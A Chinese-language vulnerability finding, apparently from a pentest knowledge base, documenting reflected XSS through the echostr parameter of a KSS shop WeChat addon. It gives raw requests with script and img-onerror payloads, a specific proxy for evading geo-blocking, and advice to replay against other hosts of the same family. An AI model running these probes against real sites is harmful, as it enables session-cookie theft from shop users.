# KSS/卡速售系 /addons/wechat/index/index?echostr= 输出编码缺口（payload 级实证）

> 与既有条目 `微信插件回调-addons-wechat-index-index-完全未验签-随机-signature-下-echos`（id 27831，category=auth-bypass）的关系：
> 那条覆盖「零验签 + KSSID Cookie 属性 + in-band XXE 判死」，并由其诚实边界明确写着「未投 HTML payload，output encoding 未定性」。
> **本条是该同一 handler 输出编码面的首个 payload 级实证**，两条互补：一条回答「谁能进」，一条回答「进来之后能不能当 HTML 执行」。

## 0. 结论速览

| 观测 | 结论 |
|---|---|
| `?echostr=probe9f2c` → 200 / 9B，正文逐字节等于入参 | 原样反射，非固定串兜底 |
| `?echostr=<script>alert(1)</script>` → 200 / 25B，首字节 `0x3c` | `<` 未实体化，脚本标签按 HTML 解析 |
| `?echostr="><img src=x onerror=alert(1)>` → 首两字节 `0x22 0x3e` | `">` 原样，可闭合属性/标签并注入事件属性 |
| `?echostr={{7*7}}` → 回显 `{{7*7}}`（7B，未求值） | 排除 SSTI，确认只是输出未编码 |
| `Content-Type: text/html; charset=utf-8`，无 CSP、无 `X-Content-Type-Options` | 反射内容按 HTML 解释，无内联脚本兜底拦截 |
| `Set-Cookie: KSSID=<32hex>; path=/` | 无 HttpOnly ⇒ 一旦页面内执行脚本可 `document.cookie` 直读会话 |
| 请求不带 `signature`/`timestamp`/`nonce`/`Sign`/`Authorization` 仍 200 | `/addons` 命名空间不过签名层，反射链接构造门槛为零 |

## 1. 前置条件

- 目标为卡速售/KSS 系 PHP 商城，`/addons/wechat/index/index` 可达且 wechat 插件已启用。
- **一个对该目标可用的国内 HTTP 出口**（最大假阴性来源：本目标直连与平台默认代理均返回 `200` + `Content-Length: 0` 空体；本次用 CONNECT 隧道走国内代理 `58.33.109.114:2021`）。
- 工具：python3 裸 socket 自拼 HTTP，或 `requests(trust_env=False)` + 显式 proxies，或 curl `--proxy`。
- 零账号、零 Cookie、零 Token；不需要微信 `token`/`AppSecret`。
- 串行间隔 ≥2.5s，只发最小 GET。

## 2. 四发取证（原始请求）

### [1] 基线：确认原样回写

```http
GET /addons/wechat/index/index?echostr=probe9f2c HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,*/*;q=0.8
Connection: close
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 9
Set-Cookie: KSSID=<REDACTED-32HEX>; expires=Thu, 19-Nov-2026 11:46:20 GMT; path=/

probe9f2c
```

判据：`body_hex=70726f626539663263`，长度 9 = `probe9f2c` 长度，逐字节相同。

### [2] 核心判据：`<` 未实体化

```http
GET /addons/wechat/index/index?echostr=%3Cscript%3Ealert%281%29%3C%2Fscript%3E HTTP/1.1
Host: <HOST>
User-Agent: <同 [1]>
Accept: text/html,application/xhtml+xml,*/*;q=0.8
Connection: close
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 25

<script>alert(1)</script>
```

判据（逐字节，不做肉眼近似）：

- 响应体首字节 `0x3c`（`<`），**不是** `&lt;` 的 `0x26 0x6c 0x74` ⇒ 未做 HTML 实体化，原样反射成立。
- 无 `Content-Security-Policy`、无 `X-Content-Type-Options: nosniff` ⇒ 反射串按 HTML 而非纯文本解析。

### [3] 属性上下文闭合

```http
GET /addons/wechat/index/index?echostr=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E HTTP/1.1
Host: <HOST>
User-Agent: <同 [1]>
Accept: text/html,application/xhtml+xml,*/*;q=0.8
Connection: close
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 30

"><img src=x onerror=alert(1)>
```

判据：`body_hex` 首两字节 `0x22 0x3e`（`">`）原样 ⇒ 可闭合属性/标签，`onerror` 事件属性注入路径成立，不依赖 `<script>` 是否被过滤。

### [4] 阴性对照：排除 SSTI

```http
GET /addons/wechat/index/index?echostr=%7B%7B7%2A7%7D%7D HTTP/1.1
Host: <HOST>
User-Agent: <同 [1]>
Accept: text/html,application/xhtml+xml,*/*;q=0.8
Connection: close
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 7

{{7*7}}
```

判据：回显 `{{7*7}}` 而非 `49` ⇒ 模板表达式未被求值，确认该点只是单纯输出未编码，不是 SSTI。

## 3. 判定表

| 观测 | 结论 |
|---|---|
| 200 且正文长度/字节 = 入参 | 原样反射成立 |
| `<script>` 首字节 `0x3c` | 输出未编码，output encoding 缺口成立 |
| 响应为 `&lt;script&gt;`（首字节 `0x26 0x6c 0x74`） | 已转义，本条不成立，只能记 info-level「反射但已编码」 |
| `">` 首两字节 `0x22 0x3e` | 属性闭合可行，可绕开仅过滤 `<` 的实现 |
| `{{7*7}}` 回 `49` | 是 SSTI，另立条目；回 `{{7*7}}` 则只是输出编码问题 |
| 200 但 `Content-Length: 0` | 出口不对（境外/平台默认），**不是阴性**，换国内代理重放 |
| 响应头出现 `Content-Security-Policy` 且阻断 inline | 降为 info（当前不存在此头） |
| `Set-Cookie: KSSID` 带 HttpOnly | Cookie 读取链不成立（但反射仍成立，当前无 HttpOnly） |

## 4. 影响与诚实边界

- 已在**服务端响应原文层面**证明：未编码反射 + 可按 HTML 解析 + 无 CSP 兜底 + 会话 Cookie 无 HttpOnly + 零凭据可达。
- **未在真实浏览器中执行 JS**（未做弹窗验证），故定 **medium** 而非 high；不得声称「已取得会话」。
- 反射为 GET 参数 `echostr`，需受害者点击构造链接；**不是存储型**。
- 证伪条件：目标侧在 nginx/应用层加上 `Content-Security-Policy` 阻断 inline script，或对 `echostr` 做 `htmlspecialchars`，则本条降为 info。
- 该族多站同构（同模板族子域共享同一 stub handler），换 HOST 重放即可扩面；扩面时同样只发最小 GET。

## 5. 失败时的常见原因

1. **走境外/平台默认出口** → `200` + `Content-Length: 0` 空体，被误判为「无反射」。必须换国内 CONNECT 出口重放。
2. **只看「回显了」不看字节** → 若目标已做 `htmlspecialchars`，正文长得相似但首字节是 `0x26`；必须 `xxd`/hex 比对。
3. **用 POST + XML body 去测** → 该 handler 收到非空 XML 只回 7B `success`（见 id 27831 的 XXE 矩阵），与输出编码无关，不要拿这个结果判阴性。
4. **路径写错** → 必须是 `/addons/wechat/index/index`；少了 `index/index` 或插件名会落到商城 404/SPA 壳。
5. **只测一个 payload** → 至少三发：基线 + `<script>` + 属性闭合，再加 `{{7*7}}` 阴性对照，否则容易把模板求值或固定串兜底误定性。
6. **用平台流量记录器找证据** → 本类目标常需外部 CONNECT 代理，平台 mitmproxy 链路无记录；以落盘的原始响应头/体（.hdr/.body）为证据。